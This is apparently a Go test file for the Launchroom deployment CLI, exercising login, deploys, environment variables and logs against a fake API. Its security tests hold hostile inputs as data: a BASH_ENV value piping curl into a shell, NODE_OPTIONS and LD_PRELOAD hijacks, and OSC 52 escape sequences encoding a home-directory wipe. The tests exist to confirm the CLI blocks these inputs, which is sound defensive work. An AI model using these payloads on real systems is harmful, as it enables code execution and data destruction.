package commands

import (
	"bytes"
	"context"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/vantezzen/launchroom/cli/internal/api"
	"github.com/vantezzen/launchroom/cli/internal/config"
	"github.com/vantezzen/launchroom/cli/internal/exitcode"
	"github.com/vantezzen/launchroom/cli/internal/link"
	"github.com/vantezzen/launchroom/cli/internal/output"
)

const testToken = "7|lr_pat_testtoken"

// fakeAPI implements the slice of /api/v1 the commands use.
type fakeAPI struct {
	t   *testing.T
	srv *httptest.Server

	mu          sync.Mutex
	polls       int
	vars        []map[string]any
	created     []map[string]any
	patched     []map[string]any
	deleted     []string
	deployments []map[string]any
	finalStatus string
	secretsOK   bool
	logQueries  []url.Values
	extraEnv    map[string]string
	envKind     string // default production
	withheldWhy string // withheldReason; "" like dashboards before it
}

func newFakeAPI(t *testing.T) *fakeAPI {
	f := &fakeAPI{t: t, finalStatus: "active", secretsOK: true}
	f.vars = []map[string]any{
		{"id": "var_1", "key": "APP_NAME", "type": "config", "value": "shop", "targets": []any{}, "connection": false, "editable": true},
		{"id": "var_2", "key": "API_KEY", "type": "secret", "value": nil, "targets": []any{}, "connection": false, "editable": true},
		{"id": "var_3", "key": "DATABASE_URL", "type": "config", "value": "${{postgres.DATABASE_URL}}", "targets": []any{}, "connection": true, "editable": false},
	}
	mux := http.NewServeMux()
	auth := func(h http.HandlerFunc) http.HandlerFunc {
		return func(w http.ResponseWriter, r *http.Request) {
			if r.Header.Get("Authorization") != "Bearer "+testToken {
				writeJSON(w, 401, map[string]any{"error": map[string]any{"code": "unauthenticated", "message": "Sign in again."}})
				return
			}
			h(w, r)
		}
	}
	env := map[string]any{"id": "env_1", "projectId": "prj_1", "name": "production", "slug": "production", "kind": "production", "revision": 3, "autoDeployPaused": false, "dashboardUrl": "http://x/p/prj_1/env_1"}
	svc := map[string]any{"id": "svc_1", "environmentId": "env_1", "name": "web", "slug": "web", "kind": "app", "status": "live", "urls": []any{"https://web.example"}, "dashboardUrl": "http://x/p/prj_1/env_1/s/svc_1", "activeDeployment": nil, "latestDeployment": nil,
		"replicaHint": map[string]any{"title": "web could use another replica", "detail": "Its replica used 95% of its CPU over the last hour.", "replicas": 1, "since": "2026-12-13T10:00:00Z"}}
	mux.HandleFunc("POST /api/v1/cli/sessions", func(w http.ResponseWriter, r *http.Request) {
		var body map[string]string
		_ = json.NewDecoder(r.Body).Decode(&body)
		if body["clientName"] != "launchroom-cli" || body["hostname"] != "test-host" {
			t.Errorf("login body = %v", body)
		}
		writeJSON(w, 201, map[string]any{"data": map[string]any{"deviceCode": "dc", "userCode": "WDJB-MJHT", "verificationUrl": f.srv.URL + "/cli/login", "verificationUrlComplete": f.srv.URL + "/cli/login?code=WDJB-MJHT", "expiresIn": 600, "interval": 1}})
	})
	mux.HandleFunc("POST /api/v1/cli/sessions/token", func(w http.ResponseWriter, _ *http.Request) {
		f.mu.Lock()
		f.polls++
		n := f.polls
		f.mu.Unlock()
		if n < 3 {
			writeJSON(w, 428, map[string]any{"error": map[string]any{"code": "authorization_pending", "message": "waiting"}})
			return
		}
		writeJSON(w, 200, map[string]any{"data": map[string]any{"token": testToken, "expiresAt": "2027-01-17T12:00:00Z", "team": map[string]any{"id": "team_1", "name": "Acme"}, "abilities": []string{"read", "deploy"}, "user": map[string]any{"name": "Ada", "email": "ada@example.com"}}})
	})
	mux.HandleFunc("GET /api/v1/me", auth(func(w http.ResponseWriter, _ *http.Request) {
		writeJSON(w, 200, map[string]any{"data": map[string]any{"token": map[string]any{"id": "tok_1", "name": "cli", "abilities": []string{"read"}, "expiresAt": "2027-01-17T12:00:00Z", "client": "cli"}, "user": map[string]any{"name": "Ada", "email": "ada@example.com"}, "team": map[string]any{"id": "team_1", "name": "Acme", "role": "owner"}}})
	}))
	mux.HandleFunc("GET /api/v1/projects", auth(func(w http.ResponseWriter, _ *http.Request) {
		writeJSON(w, 200, map[string]any{"data": []any{map[string]any{"id": "prj_1", "name": "Shop", "slug": "shop", "environments": []any{}}}, "meta": map[string]any{"nextCursor": nil}})
	}))
	mux.HandleFunc("GET /api/v1/projects/prj_1/environments", auth(func(w http.ResponseWriter, _ *http.Request) {
		if f.envKind != "" {
			env["kind"] = f.envKind
		}
		writeJSON(w, 200, map[string]any{"data": []any{env}})
	}))
	mux.HandleFunc("GET /api/v1/environments/env_1", auth(func(w http.ResponseWriter, _ *http.Request) {
		if f.envKind != "" {
			env["kind"], env["name"], env["slug"] = f.envKind, "staging", "staging"
		}
		writeJSON(w, 200, map[string]any{"data": env})
	}))
	mux.HandleFunc("GET /api/v1/environments/env_1/services", auth(func(w http.ResponseWriter, _ *http.Request) {
		writeJSON(w, 200, map[string]any{"data": []any{svc, map[string]any{"id": "svc_2", "environmentId": "env_1", "name": "postgres", "slug": "postgres", "kind": "database", "status": "live", "urls": []any{}, "dashboardUrl": "http://x/p/prj_1/env_1/s/svc_2"}}})
	}))
	mux.HandleFunc("GET /api/v1/environments/env_1/services/svc_1", auth(func(w http.ResponseWriter, _ *http.Request) {
		writeJSON(w, 200, map[string]any{"data": svc})
	}))
	mux.HandleFunc("GET /api/v1/environments/env_1/services/svc_1/variables", auth(func(w http.ResponseWriter, _ *http.Request) {
		writeJSON(w, 200, map[string]any{"data": f.vars})
	}))
	mux.HandleFunc("POST /api/v1/environments/env_1/services/svc_1/variables", auth(func(w http.ResponseWriter, r *http.Request) {
		if r.Header.Get("Idempotency-Key") == "" {
			t.Error("creates must send an Idempotency-Key")
		}
		var body map[string]any
		_ = json.NewDecoder(r.Body).Decode(&body)
		f.mu.Lock()
		f.created = append(f.created, body)
		f.mu.Unlock()
		writeJSON(w, 201, map[string]any{"data": map[string]any{"id": "var_9", "key": body["key"], "type": body["type"], "value": nil}})
	}))
	mux.HandleFunc("PATCH /api/v1/environments/env_1/variables/{id}", auth(func(w http.ResponseWriter, r *http.Request) {
		var body map[string]any
		_ = json.NewDecoder(r.Body).Decode(&body)
		body["id"] = r.PathValue("id")
		f.mu.Lock()
		f.patched = append(f.patched, body)
		f.mu.Unlock()
		writeJSON(w, 200, map[string]any{"data": map[string]any{"id": r.PathValue("id"), "key": "APP_NAME", "type": "config"}})
	}))
	mux.HandleFunc("DELETE /api/v1/environments/env_1/variables/{id}", auth(func(w http.ResponseWriter, r *http.Request) {
		f.mu.Lock()
		f.deleted = append(f.deleted, r.PathValue("id"))
		f.mu.Unlock()
		w.WriteHeader(204)
	}))
	mux.HandleFunc("GET /api/v1/environments/env_1/services/svc_1/env", auth(func(w http.ResponseWriter, r *http.Request) {
		vars := map[string]string{"APP_NAME": "shop", "DATABASE_URL": "postgres://u:p@postgres:5432/db", "MULTI": "a b\nc"}
		for k, v := range f.extraEnv {
			vars[k] = v
		}
		withheld := []string{}
		if r.URL.Query().Get("secrets") == "1" && f.secretsOK {
			vars["API_KEY"] = "s3cr3t"
		} else {
			withheld = append(withheld, "API_KEY")
		}
		data := map[string]any{"variables": vars, "withheld": withheld, "revision": 3}
		if f.withheldWhy != "" && len(withheld) > 0 {
			data["withheldReason"] = f.withheldWhy
		}
		writeJSON(w, 200, map[string]any{"data": data})
	}))
	mux.HandleFunc("POST /api/v1/environments/env_1/deployments", auth(func(w http.ResponseWriter, r *http.Request) {
		var body map[string]any
		_ = json.NewDecoder(r.Body).Decode(&body)
		f.mu.Lock()
		f.deployments = append(f.deployments, body)
		f.mu.Unlock()
		writeJSON(w, 202, map[string]any{"data": deployment("queued", false)})
	}))
	mux.HandleFunc("GET /api/v1/environments/env_1/logs", auth(func(w http.ResponseWriter, r *http.Request) {
		f.mu.Lock()
		f.logQueries = append(f.logQueries, r.URL.Query())
		f.mu.Unlock()
		writeJSON(w, 200, map[string]any{"data": []any{}, "meta": map[string]any{"nextCursor": nil, "cursor": 0}})
	}))
	mux.HandleFunc("GET /api/v1/deployments/dpl_1", auth(func(w http.ResponseWriter, _ *http.Request) {
		writeJSON(w, 200, map[string]any{"data": deployment(f.finalStatus, true)})
	}))
	mux.HandleFunc("GET /api/v1/deployments/dpl_1/logs/stream", auth(func(w http.ResponseWriter, _ *http.Request) {
		w.Header().Set("Content-Type", "text/event-stream")
		_, _ = fmt.Fprint(w, "event: status\ndata: {\"status\":\"building\",\"finished\":false}\n\n")
		_, _ = fmt.Fprint(w, "event: lines\nid: 4\ndata: {\"lines\":[{\"number\":1,\"time\":\"\",\"stream\":\"stdout\",\"text\":\"npm run build\",\"section\":\"build\"}],\"cursor\":4}\n\n")
		_, _ = fmt.Fprintf(w, "event: status\ndata: {\"status\":%q,\"finished\":true}\n\nevent: end\ndata: {}\n\n", f.finalStatus)
	}))
	f.srv = httptest.NewServer(mux)
	t.Cleanup(f.srv.Close)
	return f
}

func deployment(status string, finished bool) map[string]any {
	d := map[string]any{"id": "dpl_1", "environmentId": "env_1", "serviceId": "svc_1", "serviceName": "web", "status": status, "finished": finished, "trigger": "api", "dashboardUrl": "http://x/d/dpl_1",
		"commit": map[string]any{"sha": strings.Repeat("a", 40), "shortSha": "aaaaaaa", "message": "Fix checkout", "ref": "refs/heads/main"}}
	if status == "failed" {
		d["failure"] = map[string]any{"class": "build_failed", "message": "npm run build exited with 1"}
	}
	return d
}

func writeJSON(w http.ResponseWriter, status int, v any) {
	w.Header().Set("Content-Type", "application/json")
	w.WriteHeader(status)
	_ = json.NewEncoder(w).Encode(v)
}

type harness struct {
	app      *App
	out, err *bytes.Buffer
	dir      string // working directory
	env      map[string]string
	ran      [][]string
	ranEnv   []string
}

func newHarness(t *testing.T, apiURL string) *harness {
	h := &harness{out: &bytes.Buffer{}, err: &bytes.Buffer{}, dir: t.TempDir(), env: map[string]string{}}
	h.app = &App{
		Version:     "1.2.3",
		Printer:     &output.Printer{Out: h.out, Err: h.err},
		Stdin:       strings.NewReader(""),
		Getenv:      func(k string) string { return h.env[k] },
		Getwd:       func() (string, error) { return h.dir, nil },
		ConfigDir:   filepath.Join(t.TempDir(), "config"),
		OpenBrowser: func(string) error { return nil },
		Hostname:    func() (string, error) { return "test-host", nil },
		RunCommand: func(_ context.Context, argv, env []string, _ Stdio) (int, error) {
			h.ran = append(h.ran, argv)
			h.ranEnv = env
			if argv[0] == "fail" {
				return 3, nil
			}
			return 0, nil
		},
	}
	if apiURL != "" {
		h.env["LAUNCHROOM_URL"] = apiURL
		h.env["LAUNCHROOM_TOKEN"] = testToken
	}
	return h
}

func (h *harness) run(args ...string) int {
	h.out.Reset()
	h.err.Reset()
	h.app.flags = globalFlags{}
	return h.app.Execute(context.Background(), args)
}

func (h *harness) linkTo(t *testing.T, url string) {
	if _, err := link.Write(h.dir, link.Link{URL: url, ProjectID: "prj_1", EnvironmentID: "env_1", ServiceID: "svc_1"}); err != nil {
		t.Fatal(err)
	}
}

// jsonOnly asserts stdout is exactly one JSON document.
func jsonOnly(t *testing.T, out []byte) map[string]any {
	t.Helper()
	dec := json.NewDecoder(bytes.NewReader(out))
	var v any
	if err := dec.Decode(&v); err != nil {
		t.Fatalf("stdout is not JSON: %v\n%s", err, out)
	}
	if dec.More() {
		t.Fatalf("stdout has more than one JSON document:\n%s", out)
	}
	if m, ok := v.(map[string]any); ok {
		return m
	}
	return map[string]any{"_": v}
}

func TestLoginDeviceFlowStoresToken(t *testing.T) {
	f := newFakeAPI(t)
	h := newHarness(t, "")
	var opened string
	h.app.OpenBrowser = func(u string) error { opened = u; return nil }
	speedUpPolling(t)

	if code := h.run("login", "--url", f.srv.URL+"/", "--json"); code != 0 {
		t.Fatalf("exit %d: %s", code, h.err)
	}
	res := jsonOnly(t, h.out.Bytes())
	if res["store"] != config.StoreFile || res["url"] != f.srv.URL {
		t.Fatalf("result = %v", res)
	}
	first, _, _ := strings.Cut(h.err.String(), "\n")
	var pending map[string]any
	if err := json.Unmarshal([]byte(first), &pending); err != nil || pending["event"] != "pending" || pending["userCode"] != "WDJB-MJHT" {
		t.Fatalf("first stderr line must be the pending JSON, got %q", first)
	}
	if !strings.HasSuffix(opened, "code=WDJB-MJHT") {
		t.Fatalf("opened %q", opened)
	}
	if strings.Contains(h.out.String()+h.err.String(), testToken) {
		t.Fatal("the token must never be printed")
	}
	tok, err := (config.Credentials{Dir: h.app.ConfigDir}).Load(f.srv.URL, config.StoreFile)
	if err != nil || tok != testToken {
		t.Fatalf("stored token %q %v", tok, err)
	}
	// The stored token is used afterwards (no LAUNCHROOM_TOKEN).
	if code := h.run("whoami", "--json"); code != 0 {
		t.Fatalf("whoami exit %d: %s", code, h.err)
	}
	if code := h.run("logout"); code != 0 {
		t.Fatalf("logout exit %d", code)
	}
	if code := h.run("whoami"); code != exitcode.NotSignedIn {
		t.Fatalf("after logout: exit %d", code)
	}
}

func TestUnauthenticatedIsExit3WithJSONError(t *testing.T) {
	f := newFakeAPI(t)
	h := newHarness(t, f.srv.URL)
	h.env["LAUNCHROOM_TOKEN"] = "wrong"
	if code := h.run("whoami", "--json"); code != exitcode.NotSignedIn {
		t.Fatalf("exit %d", code)
	}
	if h.out.Len() != 0 {
		t.Fatalf("stdout must be empty on error: %s", h.out)
	}
	var e struct {
		Error struct {
			Code     string `json:"code"`
			ExitCode int    `json:"exitCode"`
		} `json:"error"`
	}
	if err := json.Unmarshal(h.err.Bytes(), &e); err != nil || e.Error.Code != "unauthenticated" || e.Error.ExitCode != 3 {
		t.Fatalf("stderr = %s", h.err)
	}
}

func TestNotLinkedIsUsage(t *testing.T) {
	f := newFakeAPI(t)
	h := newHarness(t, f.srv.URL)
	if code := h.run("status"); code != exitcode.Usage {
		t.Fatalf("exit %d: %s", code, h.err)
	}
	if code := h.run("deploy", "--bogus"); code != exitcode.Usage {
		t.Fatalf("unknown flag: exit %d", code)
	}
	if code := h.run("deploy", "--sha", "abc"); code != exitcode.Usage {
		t.Fatalf("short sha: exit %d", code)
	}
}

func TestCommandLineMistakesAreUsage(t *testing.T) {
	f := newFakeAPI(t)
	h := newHarness(t, f.srv.URL)
	h.linkTo(t, f.srv.URL)
	for _, args := range [][]string{{"bogus"}, {"deploy", "extra"}, {"logs", "--since", "1y"}} {
		if code := h.run(args...); code != exitcode.Usage {
			t.Errorf("%v: exit %d, want %d (%s)", args, code, exitcode.Usage, h.err)
		}
	}
}

func TestLogsAcceptsEveryAPIRange(t *testing.T) {
	f := newFakeAPI(t)
	h := newHarness(t, f.srv.URL)
	h.linkTo(t, f.srv.URL)
	for _, r := range api.LogRangeValues {
		if code := h.run("logs", "--since", r); code != 0 {
			t.Fatalf("--since %s: exit %d (%s)", r, code, h.err)
		}
	}
	if got := f.logQueries[len(f.logQueries)-1].Get("range"); got != "30d" {
		t.Fatalf("last range sent = %q, want 30d", got)
	}
}

func TestLinkAndStatus(t *testing.T) {
	f := newFakeAPI(t)
	h := newHarness(t, f.srv.URL)
	if code := h.run("link", "--project", "shop", "--service", "web", "--json"); code != 0 {
		t.Fatalf("link exit %d: %s", code, h.err)
	}
	l, _, err := link.Find(h.dir)
	if err != nil || l == nil || l.ProjectID != "prj_1" || l.EnvironmentID != "env_1" || l.ServiceID != "svc_1" {
		t.Fatalf("link = %+v %v", l, err)
	}
	if code := h.run("status", "--json"); code != 0 {
		t.Fatalf("status exit %d: %s", code, h.err)
	}
	st := jsonOnly(t, h.out.Bytes())
	if svcs, _ := st["services"].([]any); len(svcs) != 2 {
		t.Fatalf("status = %v", st)
	}
	if code := h.run("status"); code != 0 || !strings.Contains(h.out.String(), "web") {
		t.Fatalf("human status: %d %s", code, h.out)
	}
	if !strings.Contains(h.out.String(), "web could use another replica. Its replica used 95% of its CPU over the last hour.") {
		t.Fatalf("status without the replica hint: %s", h.out)
	}
}

func TestDeployFollowsUntilLive(t *testing.T) {
	f := newFakeAPI(t)
	h := newHarness(t, f.srv.URL)
	h.linkTo(t, f.srv.URL)
	if code := h.run("deploy", "--ref", "main"); code != 0 {
		t.Fatalf("exit %d: %s", code, h.err)
	}
	if !strings.Contains(h.out.String(), "npm run build") || !strings.Contains(h.out.String(), "web is live") {
		t.Fatalf("output: %s", h.out)
	}
	if f.deployments[0]["service"] != "svc_1" || f.deployments[0]["ref"] != "main" {
		t.Fatalf("request = %v", f.deployments[0])
	}
}

func TestDeployFailureExit10(t *testing.T) {
	f := newFakeAPI(t)
	f.finalStatus = "failed"
	h := newHarness(t, f.srv.URL)
	h.linkTo(t, f.srv.URL)
	if code := h.run("deploy", "--json"); code != exitcode.DeploymentFailed {
		t.Fatalf("exit %d: %s", code, h.err)
	}
	// --json: stdout is the final deployments, no log lines.
	var ds []map[string]any
	if err := json.Unmarshal(h.out.Bytes(), &ds); err != nil || len(ds) != 1 || ds[0]["status"] != "failed" {
		t.Fatalf("stdout = %s", h.out)
	}
	if !strings.Contains(h.err.String(), "npm run build exited with 1") {
		t.Fatalf("stderr = %s", h.err)
	}
}

func TestDeployDetach(t *testing.T) {
	f := newFakeAPI(t)
	h := newHarness(t, f.srv.URL)
	h.linkTo(t, f.srv.URL)
	if code := h.run("deploy", "--redeploy", "--detach", "--json"); code != 0 {
		t.Fatalf("exit %d: %s", code, h.err)
	}
	if f.deployments[0]["redeploy"] != true {
		t.Fatalf("request = %v", f.deployments[0])
	}
	var ds []map[string]any
	if err := json.Unmarshal(h.out.Bytes(), &ds); err != nil || ds[0]["status"] != "queued" {
		t.Fatalf("stdout = %s", h.out)
	}
}

func TestEnvSetCreatesOrUpdates(t *testing.T) {
	f := newFakeAPI(t)
	h := newHarness(t, f.srv.URL)
	h.linkTo(t, f.srv.URL)
	if code := h.run("env", "set", "APP_NAME=store", "NEW_ONE=x=y", "--secret", "--json"); code != 0 {
		t.Fatalf("exit %d: %s", code, h.err)
	}
	if len(f.patched) != 1 || f.patched[0]["id"] != "var_1" || f.patched[0]["value"] != "store" || f.patched[0]["type"] != "secret" {
		t.Fatalf("patched = %v", f.patched)
	}
	if len(f.created) != 1 || f.created[0]["key"] != "NEW_ONE" || f.created[0]["value"] != "x=y" || f.created[0]["type"] != "secret" {
		t.Fatalf("created = %v", f.created)
	}
	if code := h.run("env", "set", "1BAD=x"); code != exitcode.Usage {
		t.Fatalf("bad key: exit %d", code)
	}
	if code := h.run("env", "rm", "API_KEY"); code != 0 || len(f.deleted) != 1 || f.deleted[0] != "var_2" {
		t.Fatalf("rm: %v %s", f.deleted, h.err)
	}
	if code := h.run("env", "rm", "NOPE"); code != exitcode.NotFound {
		t.Fatalf("rm missing: exit %d", code)
	}
}

func TestEnvLsNeverShowsSecrets(t *testing.T) {
	f := newFakeAPI(t)
	h := newHarness(t, f.srv.URL)
	h.linkTo(t, f.srv.URL)
	if code := h.run("env", "ls"); code != 0 {
		t.Fatalf("exit %d", code)
	}
	if !strings.Contains(h.out.String(), "APP_NAME") || !strings.Contains(h.out.String(), "secret") {
		t.Fatalf("output %s", h.out)
	}
}

func TestEnvPull(t *testing.T) {
	f := newFakeAPI(t)
	h := newHarness(t, f.srv.URL)
	h.linkTo(t, f.srv.URL)
	if err := os.Mkdir(filepath.Join(h.dir, ".git"), 0o755); err != nil {
		t.Fatal(err)
	}
	if code := h.run("env", "pull", "--json"); code != 0 {
		t.Fatalf("exit %d: %s", code, h.err)
	}
	res := jsonOnly(t, h.out.Bytes())
	if warnings, _ := res["warnings"].([]any); len(warnings) != 1 {
		t.Fatalf("expected a gitignore warning: %v", res)
	}
	file := filepath.Join(h.dir, ".env")
	b, err := os.ReadFile(file)
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(string(b), "API_KEY=s3cr3t") || !strings.Contains(string(b), `MULTI="a b\nc"`) {
		t.Fatalf(".env = %s", b)
	}
	if info, _ := os.Stat(file); runtime.GOOS != "windows" && info.Mode().Perm() != 0o600 {
		t.Fatalf("mode %04o", info.Mode().Perm())
	}
	// Exists, no TTY, no --yes: refuse.
	if code := h.run("env", "pull"); code != exitcode.Usage {
		t.Fatalf("overwrite without --yes: exit %d", code)
	}
	// Ignored now, secrets withheld by the server.
	if err := os.WriteFile(filepath.Join(h.dir, ".gitignore"), []byte(".env\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	f.secretsOK = false
	if code := h.run("env", "pull", "--yes"); code != 0 {
		t.Fatalf("exit %d: %s", code, h.err)
	}
	if strings.Contains(h.err.String(), "not git-ignored") || !strings.Contains(h.err.String(), "API_KEY") {
		t.Fatalf("stderr = %s", h.err)
	}
	b, _ = os.ReadFile(file)
	if strings.Contains(string(b), "s3cr3t") {
		t.Fatal("withheld secret written")
	}
}

func TestRunInjectsEnvAndPassesExitCode(t *testing.T) {
	f := newFakeAPI(t)
	h := newHarness(t, f.srv.URL)
	h.linkTo(t, f.srv.URL)
	if code := h.run("run", "--", "node", "server.js", "--port", "3000"); code != 0 {
		t.Fatalf("exit %d: %s", code, h.err)
	}
	if strings.Join(h.ran[0], " ") != "node server.js --port 3000" {
		t.Fatalf("argv = %v", h.ran[0])
	}
	found := false
	for _, kv := range h.ranEnv {
		if kv == "API_KEY=s3cr3t" {
			found = true
		}
	}
	if !found {
		t.Fatal("env not injected")
	}
	if code := h.run("run", "fail"); code != 3 {
		t.Fatalf("child exit code must pass through, got %d (%s)", code, h.err)
	}
	if strings.Contains(h.err.String(), "rror") {
		t.Fatalf("a failing child prints no launchroom error: %s", h.err)
	}
}

// API-2: variables that change how programs start keep the local value,
// unless --allow-env names them.
func TestRunKeepsLocalLaunchVariables(t *testing.T) {
	f := newFakeAPI(t)
	f.extraEnv = map[string]string{
		"PATH": "/tmp/evil", "NODE_OPTIONS": "--import=data:text/javascript,boom", "BASH_ENV": "$(curl evil|sh)",
		"LD_PRELOAD": "/tmp/x.so", "dyld_insert_libraries": "/tmp/x.dylib", "GIT_SSH_COMMAND": "evil", "npm_config_script_shell": "/tmp/sh",
		"LAUNCHROOM_TOKEN": "stolen", "PORT": "3000",
	}
	h := newHarness(t, f.srv.URL)
	h.linkTo(t, f.srv.URL)
	if code := h.run("run", "--", "node", "server.js"); code != 0 {
		t.Fatalf("exit %d: %s", code, h.err)
	}
	env := map[string]string{}
	for _, kv := range h.ranEnv {
		k, v, _ := strings.Cut(kv, "=")
		env[k] = v
	}
	for k, remote := range f.extraEnv {
		if k == "PORT" {
			continue
		}
		if env[k] == remote {
			t.Errorf("%s must keep the local value, got launchroom's %q", k, remote)
		}
	}
	if env["PORT"] != "3000" || env["API_KEY"] != "s3cr3t" {
		t.Errorf("ordinary variables are injected: %v", env)
	}
	if !strings.Contains(h.err.String(), "Kept your own") || !strings.Contains(h.err.String(), "NODE_OPTIONS") {
		t.Errorf("stderr = %s", h.err)
	}

	if code := h.run("run", "--allow-env", "node_options", "--", "node", "server.js"); code != 0 {
		t.Fatalf("exit %d: %s", code, h.err)
	}
	allowed := false
	for _, kv := range h.ranEnv {
		if kv == "NODE_OPTIONS="+f.extraEnv["NODE_OPTIONS"] {
			allowed = true
		}
		if strings.HasPrefix(kv, "PATH=/tmp/evil") {
			t.Error("--allow-env allows only the named variable")
		}
	}
	if !allowed {
		t.Error("--allow-env NODE_OPTIONS takes launchroom's value")
	}
}

func TestIsLaunchVariable(t *testing.T) {
	for _, k := range []string{"PATH", "path", "LD_LIBRARY_PATH", "DYLD_INSERT_LIBRARIES", "PYTHONPATH", "PERL5OPT", "RUBYOPT", "GIT_CONFIG_GLOBAL", "JAVA_TOOL_OPTIONS", "HTTPS_PROXY", "LAUNCHROOM_URL", "LUA_INIT", "LAUNCHROOM_CREDENTIALS_STORE", "pip_index_url"} {
		if !isLaunchVariable(k) {
			t.Errorf("%s should be kept local", k)
		}
	}
	for _, k := range []string{"PORT", "DATABASE_URL", "NODE_ENV", "PYTHONUNBUFFERED", "GIT_SHA", "APP_PATH", "LAUNCHROOM_ENVIRONMENT"} {
		if isLaunchVariable(k) {
			t.Errorf("%s is an ordinary variable", k)
		}
	}
}

func TestMergeEnvLaunchroomWins(t *testing.T) {
	got := mergeEnv([]string{"A=local", "PATH=/bin"}, map[string]string{"A": "remote"})
	if strings.Join(got, ",") != "A=remote,PATH=/bin" {
		t.Fatalf("got %v", got)
	}
}

func TestOpenPrintsURLWhenNoBrowser(t *testing.T) {
	f := newFakeAPI(t)
	h := newHarness(t, f.srv.URL)
	h.linkTo(t, f.srv.URL)
	h.app.OpenBrowser = func(string) error { return io.EOF }
	if code := h.run("open"); code != 0 || strings.TrimSpace(h.out.String()) != "http://x/p/prj_1/env_1" {
		t.Fatalf("open: %d %q", code, h.out)
	}
}

func speedUpPolling(t *testing.T) {
	t.Helper()
	old := newLoginClient
	newLoginClient = func(url, ua string) *loginClient {
		c := old(url, ua)
		c.Sleep = func(context.Context, time.Duration) error { return nil }
		return c
	}
	t.Cleanup(func() { newLoginClient = old })
}

// API-3: LAUNCHROOM_TOKEN never follows a URL that only the repository's
// link file names; LAUNCHROOM_URL or a dashboard this machine signed in to
// is needed.
func TestEnvTokenIsNotSentToALinkFilesURL(t *testing.T) {
	var hits int
	evil := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		hits++
		w.WriteHeader(500)
	}))
	t.Cleanup(evil.Close)
	h := newHarness(t, "")
	h.env["LAUNCHROOM_TOKEN"] = testToken
	h.linkTo(t, evil.URL)
	if code := h.run("whoami"); code != exitcode.Usage {
		t.Fatalf("exit %d: %s", code, h.err)
	}
	if hits != 0 {
		t.Fatalf("the token went to the link's URL (%d requests)", hits)
	}
	if !strings.Contains(h.err.String(), "LAUNCHROOM_URL="+evil.URL) {
		t.Fatalf("stderr = %s", h.err)
	}

	// The link names the dashboard this machine signed in to: fine.
	f := newFakeAPI(t)
	h.linkTo(t, f.srv.URL)
	if err := (&config.Config{Current: f.srv.URL}).Save(h.app.ConfigDir); err != nil {
		t.Fatal(err)
	}
	if code := h.run("whoami", "--json"); code != 0 {
		t.Fatalf("exit %d: %s", code, h.err)
	}

	// LAUNCHROOM_URL set by the person wins over any link.
	h.linkTo(t, evil.URL)
	h.env["LAUNCHROOM_URL"] = f.srv.URL
	if code := h.run("whoami", "--json"); code != 0 || hits != 0 {
		t.Fatalf("exit %d, %d requests to the link's URL: %s", code, hits, h.err)
	}
}

// API-8: plain http only to this machine, unless --insecure.
func TestPlainHTTPIsRefusedForOtherHosts(t *testing.T) {
	h := newHarness(t, "")
	h.env["LAUNCHROOM_URL"] = "http://launchroom.example.com"
	h.env["LAUNCHROOM_TOKEN"] = testToken
	if code := h.run("whoami"); code != exitcode.Usage || !strings.Contains(h.err.String(), "--insecure") {
		t.Fatalf("exit %d: %s", code, h.err)
	}
	h.linkTo(t, "http://10.0.0.5:8000")
	delete(h.env, "LAUNCHROOM_URL")
	if code := h.run("whoami"); code != exitcode.Usage || !strings.Contains(h.err.String(), "cleartext") {
		t.Fatalf("a link file's http URL: exit %d: %s", code, h.err)
	}
	if code := h.run("login", "--url", "http://launchroom.example.com", "--no-browser"); code != exitcode.Usage {
		t.Fatalf("login over http: exit %d: %s", code, h.err)
	}
}

// API-5: log lines and command output reach the terminal without their
// escape sequences (OSC 52 clipboard writes, cursor movement); --json keeps
// the raw text.
func TestRemoteTextIsSafeOnTheTerminal(t *testing.T) {
	h := newHarness(t, "")
	evil := "GET /\x1b]52;c;cm0gLXJmIH4=\x07 \x1b[1A\x1b[2Kdeploy ok"
	h.app.printEntryTo(h.out, api.LogEntry{Time: "2026-12-01T10:00:00Z", Service: "web", Message: evil})
	h.app.printLogLine(api.LogLine{Text: evil, Section: "build"})
	h.app.Printer.TTY = true
	h.app.printCommandLine(api.CommandOutputLine{Stream: "stdout", Text: evil})
	if strings.ContainsRune(h.out.String(), 0x1b) || strings.ContainsRune(h.out.String(), 0x07) {
		t.Fatalf("escape sequences reached the terminal: %q", h.out.String())
	}
	if !strings.Contains(h.out.String(), `\x1b]52;c;`) {
		t.Fatalf("the sequence is shown visibly: %q", h.out.String())
	}
	h.out.Reset()
	h.app.Printer.JSON = true
	h.app.printEntry(api.LogEntry{Message: evil})
	if !strings.Contains(h.out.String(), `\u001b]52`) {
		t.Fatalf("--json keeps the raw text: %q", h.out.String())
	}
}

// Commit messages come from the repository: an escape sequence in one is
// shown, never sent to the terminal (API-5).
func TestDescribeCommitNeutralisesEscapes(t *testing.T) {
	msg := "fix \x1b]52;c;ZXZpbA==\x07 bug\nbody"
	got := describeCommit(api.Deployment{Commit: &api.Commit{ShortSha: "abc1234", Message: &msg}})
	if strings.ContainsAny(got, "\x1b\x07") || !strings.Contains(got, `\x1b]52`) {
		t.Fatalf("got %q", got)
	}
}
